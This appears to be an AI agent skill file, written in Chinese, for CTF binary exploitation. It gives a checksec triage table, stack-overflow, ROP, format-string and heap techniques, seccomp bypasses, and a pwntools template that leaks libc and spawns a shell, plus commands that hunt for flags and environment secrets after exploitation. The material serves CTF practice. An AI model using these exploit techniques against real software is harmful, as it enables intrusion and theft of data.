---
name: ctf-pwn
description: CTF Pwn/二进制利用手法库。checksec 判读、栈溢出/ROP、格式化字符串、整数/堆利用、libc 泄漏、seccomp 与 ORW、栈迁移，附 pwntools 模板。附件是 ELF/PE 且配合 nc 服务时调用。
---

# CTF Pwn（二进制利用）

## 何时进入

- 附件是 ELF/PE，题面给了 `nc host port` 或本地运行会读输入。
- 保护开启情况已知或待查（先 `checksec`）。

## 0. 三十秒定位

```bash
file ./chall && checksec --file=./chall
readelf -hl ./chall | head -40          # PIE/RELRO/NX/Canary/架构
strings -a ./chall | grep -iE 'flag|/bin/sh|system'
./chall                                  # 先跑一遍看交互
ldd ./chall                              # libc 版本（给了 libc.so.6 必须用附件版本）
```

| 项 | 关闭时的利用空间 |
|---|---|
| NX disabled | 直接跳 shellcode，或 mprotect 后跳 |
| Canary found | 需泄漏 canary（%p、puts 越界、栈残留） |
| PIE disabled | 固定地址，gadget 直接写 |
| No/Partial RELRO | 可写 GOT，__free_hook/__malloc_hook/GOT 劫持可用 |
| Full RELRO | 只能打栈/堆/exit_funcs/_IO_file |

## 1. 手法矩阵

### 栈溢出
- 找偏移：`cyclic 200` → crash → `cyclic -l` 或 `pattern offset`。
- ret2text / ret2syscall（`pop rdi;rsi;rdx;syscall`，`execve("/bin/sh",0,0)`）。
- ret2libc：泄漏 puts/write 真实地址 → 减偏移得 base → 二进栈打 `system("/bin/sh")`。
- 栈迁移：`leave;ret` 或 `pop rsp;ret` 迁到 .bss/堆；**16 字节溢出 + 无泄漏**时找 `sub rsp,imm;ret` 搬回自己的栈缓冲（见下方「关键坑」）。
- ret2csu：64 位缺 gadget 用 `__libc_csu_init`。

### 格式化字符串
```python
p.sendline(b'%7$p')                      # 定位栈偏移
p.sendline(fmtstr_payload(6, {elf.got['printf']: elf.plt['system']}))
```

### 堆
| 手法 | glibc | 关键点 |
|---|---|---|
| fastbin dup/double free | 全版本 | free(a);free(b);free(a)，校验 size/fd |
| tcache poisoning | ≥2.26 | 改 next；≥2.32 处理 safe-linking（next>>12） |
| unsorted bin leak | 全版本 | free 大块读 main_arena 偏移得 libc |
| tcache stashing unlink | 2.27–2.31 | 小/大 bin 交叉写 |
| house of force/orange | 旧版 | top chunk / _IO_FILE 链（看版本 vtable 校验） |

### 沙箱
`seccomp-tools dump ./chall` 看允许 syscall；只有 read/write/open 打 **ORW**（open/read/write 读 /flag）。坑：execve 禁但 execveat 允许；open 禁但 openat 允许。

### 其他
整数溢出越界读写、off-by-one/null 改 size、2.31+ 全开题打 _IO_FILE/exit_funcs/setcontext。

## 2. pwntools 模板

```python
from pwn import *
context(log_level='debug', arch='amd64', os='linux')
io = process('./chall')                  # 远程 remote('host', port)
elf = ELF('./chall'); libc = ELF('./libc.so.6')
sl, ru = io.sendline, io.recvuntil

sl(b'%7$p'); leak = int(ru(b'\n')[:-1], 16)
libc.address = leak - libc.sym['puts']
rop = ROP(libc); rop.raw(rop.ret); rop.call(libc.sym['system'], [next(libc.search(b'/bin/sh'))])
sl(flat({0x48: rop.chain()})); io.interactive()
```

## 3. 关键坑（沉淀真实失败）

- **栈对齐**：`system` 里 `movaps` 崩时，payload 前多塞一个 `ret`（双 ret）。
- **libc 版本不对**：远程用题目给的 `libc.so.6`，别用本机；`patchelf --set-interpreter` 对齐。
- **read 竞态**：payload + 后续数据（如 "/bin/sh\0"）要**一次性 send**，否则 `read` 可能只读到部分字节导致溢出不完整。
- **16 字节溢出 + 无泄漏**：常规 `leave;ret` 迁 .bss 会因 bss 空而失败；找函数尾部的 `sub rsp,imm;ret`（或 `add rsp,-imm;ret`）把 rsp 搬回**自己的栈缓冲**，ROP 链直接躺在缓冲里执行，无需知道绝对地址。链前按落点垫偏移。
- **IO 缓冲**：`recvuntil` 卡住多半是提示结尾不是换行；先 `recv(timeout=1)` 看真实返回。
- **一次性服务**：连接断开状态重置，脚本要一次跑通。
- **flag 位置**：有 shell 先 `cat /flag* /home/*/flag*; env | grep -i flag`；远程 `/dev/null` 常不可写，别用 `2>/dev/null`。
- **flag 前缀**：看平台（flag{ / DASCTF{ / CTF2{ / NSSCTF{ / SYC{ ...），别死磕 flag{。

## 4. 完成定义

- **有 flag**：`research_status` 提交完整 exp（脚本文件路径）+ 关键地址/偏移 + flag 原文 + 证据回显。
- **无 flag**：说明已确认的漏洞点，阻塞在「泄漏不出来 / 缺 gadget / 无可用 syscall / 缺 libc」，并给下一步需要的材料。未拿到 flag 本身**不构成阻塞**。
